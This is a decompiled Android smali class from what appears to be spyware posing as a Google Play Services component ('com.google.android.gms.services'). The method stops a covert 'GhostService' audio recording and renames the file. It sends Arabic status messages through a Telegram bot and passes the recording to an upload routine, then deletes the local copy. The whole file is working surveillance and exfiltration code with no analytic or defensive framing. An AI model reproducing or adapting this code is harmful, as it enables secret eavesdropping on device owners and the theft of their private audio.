.class Lcom/google/android/gms/services/Features$15;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->stopAudioRecording()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# direct methods
.method constructor <init>()V
    .locals 0

    .prologue
    .line 1174
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 6

    .prologue
    .line 1178
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->recorder:Landroid/media/MediaRecorder;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    if-eqz v0, :cond_0

    .line 1180
    :try_start_1
    sget-object v0, Lcom/google/android/gms/services/GhostService;->recorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->stop()V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    .line 1182
    :goto_0
    :try_start_2
    sget-object v0, Lcom/google/android/gms/services/GhostService;->recorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V

    .line 1183
    const/4 v0, 0x0

    sput-object v0, Lcom/google/android/gms/services/GhostService;->recorder:Landroid/media/MediaRecorder;

    .line 1185
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->isRecording:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 1187
    sget-object v0, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    if-eqz v0, :cond_3

    sget-object v0, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v0

    if-eqz v0, :cond_3

    .line 1188
    sget-object v0, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v0

    .line 1189
    const-wide/16 v2, 0x1388

    cmp-long v2, v0, v2

    if-lez v2, :cond_2

    .line 1191
    sget-object v2, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    .line 1192
    sget-object v2, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    invoke-virtual {v2}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v2

    .line 1195
    const-string v3, "\u0660"

    const-string v4, "0"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "\u0661"

    const-string v4, "1"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "\u0662"

    const-string v4, "2"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "\u0663"

    const-string v4, "3"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "\u0664"

    const-string v4, "4"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    .line 1196
    const-string v3, "\u0665"

    const-string v4, "5"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "\u0666"

    const-string v4, "6"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "\u0667"

    const-string v4, "7"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "\u0668"

    const-string v4, "8"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "\u0669"

    const-string v4, "9"

    invoke-virtual {v2, v3, v4}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v2

    .line 1198
    new-instance v3, Ljava/lang/StringBuilder;

    sget-object v4, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    invoke-virtual {v4}, Ljava/io/File;->getParent()Ljava/lang/String;

    move-result-object v4

    invoke-static {v4}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v4

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v4, "/"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    .line 1199
    new-instance v4, Ljava/io/File;

    invoke-direct {v4, v3}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 1201
    sget-object v3, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    invoke-virtual {v3, v4}, Ljava/io/File;->renameTo(Ljava/io/File;)Z

    move-result v3

    if-eqz v3, :cond_1

    .line 1202
    sput-object v4, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    .line 1203
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "\ud83d\udcdd *[ \u0625\u0635\u0644\u0627\u062d ]* \u062a\u0645 \u0625\u0635\u0644\u0627\u062d \u0627\u0633\u0645 \u0627\u0644\u0645\u0644\u0641: "

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 1206
    :cond_1
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udce4 *[ \u0625\u0631\u0633\u0627\u0644 \u0627\u0644\u062a\u0633\u062c\u064a\u0644 ]* \u062c\u0627\u0631\u064a \u0625\u0631\u0633\u0627\u0644 \u0627\u0644\u0645\u0644\u0641 \u0627\u0644\u0635\u0648\u062a\u064a ("

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-wide/16 v4, 0x400

    div-long/2addr v0, v4

    invoke-virtual {v2, v0, v1}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " KB)"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 1209
    sget-object v0, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->access$5(Ljava/lang/String;)V

    .line 1211
    sget-object v0, Lcom/google/android/gms/services/GhostService;->lastRecordedFile:Ljava/io/File;

    invoke-virtual {v0}, Ljava/io/File;->delete()Z

    .line 1221
    :goto_1
    return-void

    .line 1213
    :cond_2
    const-string v0, "\u274c \u0641\u0634\u0644 \u0627\u0644\u062a\u0633\u062c\u064a\u0644: \u062d\u062c\u0645 \u0627\u0644\u0645\u0644\u0641 \u0635\u063a\u064a\u0631 \u062c\u062f\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0

    goto :goto_1

    .line 1218
    :catch_0
    move-exception v0

    .line 1219
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u062e\u0637\u0623: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_1

    .line 1216
    :cond_3
    :try_start_3
    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u062a\u0633\u062c\u064a\u0644 \u0644\u0644\u0625\u0631\u0633\u0627\u0644"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_3
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_3} :catch_0

    goto :goto_1

    :catch_1
    move-exception v0

    goto/16 :goto_0
.end method
